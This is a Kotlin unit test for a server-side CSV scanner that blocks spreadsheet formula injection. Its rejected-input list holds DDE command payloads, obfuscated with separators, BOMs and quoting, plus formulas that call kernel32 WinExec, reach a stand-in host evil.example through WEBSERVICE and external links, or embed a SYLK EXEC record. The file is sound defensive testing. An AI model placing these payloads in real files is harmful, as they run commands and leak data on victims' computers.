package backoffice.server.attachment

import backoffice.server.web.ApiException
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.assertDoesNotThrow
import org.junit.jupiter.api.assertThrows

/** CSV 의 위험한 수식 (docs/21. 파일 저장.md §4-8, 보안 점검 F15) */
class CsvScanTest {
    @Test
    fun `프로그램을 부르거나 바깥으로 연결하는 수식과 SYLK 는 거절한다`() {
        for (bad in listOf(
            "=cmd|' /C calc'!A0",
            "a,b\n1,=cmd|' /C calc'!A0",
            "sep=;\na;-1+cmd|' /C a,b'!A0",
            "a,\"=cmd|' /C \"\"a\"\", b\n c'!A0\"",
            "\uFEFF@SUM(1)*cmd|'/C calc'!A0",
            "sep=x\naxb\n1x=cmd|' /C a,b;c'!A0",
            "a, \"\"+cmd|'/C calc'!A0",
            "='\\\\evil\\s\\[a.xls]S'!A1",
            "+'https://evil.example/[a.xls]S'!A1",
            "=WEBSERVICE(\"http://evil.example\")",
            "a,=CALL (\"kernel32\",\"WinExec\")",
            "ID;PWXL;N;E\nC;X1;Y1;K0;ECMD",
        )) {
            assertThrows<ApiException>(bad) { CsvScan.check(bad.toByteArray()) }
        }
    }

    @Test
    fun `보통 CSV 는 받는다`() {
        for (good in listOf(
            "ID,이름,전화\n1,홍길동,+82-10\n2,-,-3.5\n",
            "=HYPERLINK(\"https://example.com\",\"클릭\"),=IMAGE(\"https://example.com/a.png\")",
            "합계,=A1+B1,=SUM(A1:A3),=\"001\"",
            "메모\n- 자세히: https://example.com/a 확인!\n\"그는 \"\"예\"\" 라고, 했다\"",
            "주소,https://example.com/a?b=c|d!\n@담당자,a|b!",
            "",
        )) {
            assertDoesNotThrow { CsvScan.check(good.toByteArray()) }
        }
    }

    @Test
    fun `30MB CSV 도 곧 끝난다`() {
        for (unit in listOf("-", "\"", "=[", "=A1,", "=CALL ")) {
            val raw = unit.repeat(30 * 1024 * 1024 / unit.length).toByteArray()
            val t = System.nanoTime()
            runCatching { CsvScan.check(raw) }
            val ms = (System.nanoTime() - t) / 1_000_000
            assertTrue(ms < 5000, "$unit ${ms}ms")
        }
    }
}
